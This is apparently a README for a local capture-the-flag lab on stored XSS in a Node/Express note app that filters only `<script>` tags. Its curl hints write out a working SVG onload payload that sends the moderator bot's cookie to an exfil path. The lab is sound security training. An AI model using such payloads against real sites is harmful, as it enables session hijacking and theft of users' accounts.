# Stored XSS — Medium

**Category:** 03-xss
**Stack:** Node.js / Express / jsdom (admin bot)
**Difficulty:** Medium — a naive blacklist filter is now in place

## Objective

NoteDrop now strips the literal substring `<script>` (and `</script>`)
from posted content. Get past it and leak the moderator bot's cookie.

Flag: `FLAG{stored_xss_medium_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 11102
```

Visit: `http://localhost:11102`

## Tools to Use

- **Burp Suite** (Repeater) — iterate on bypass payloads against
  `POST /notes`
- **curl** — to post the working payload and trigger/poll the review

## Hints

See Lab 1 (Reflected XSS) Medium's hints — the underlying filter, and
the bypass, are identical. The only difference is where the payload
lives: here it's stored and fires for the moderator bot automatically,
with no URL submission step needed at all.

## Curl Hints

```bash
# Confirm the filter strips this:
curl -s -X POST http://localhost:11102/notes \
  --data-urlencode 'content=<script>fetch(1)</script>'
curl -s http://localhost:11102/notes

# Bypass with SVG onload, post it, then trigger review:
curl -s -X POST http://localhost:11102/notes \
  --data-urlencode 'content=<svg onload=fetch("/exfil?stolen="+document.cookie)>'

curl -s http://localhost:11102/flag-for-review
sleep 2
curl -s http://localhost:11102/check-solve
```

## What's Actually Happening (read after solving)

Same root cause as Lab 1's medium tier — a tag blacklist instead of
context-aware encoding — but notice you didn't need to trick anyone into
clicking a link this time. The payload just had to be sitting on the
board when the moderator looked.
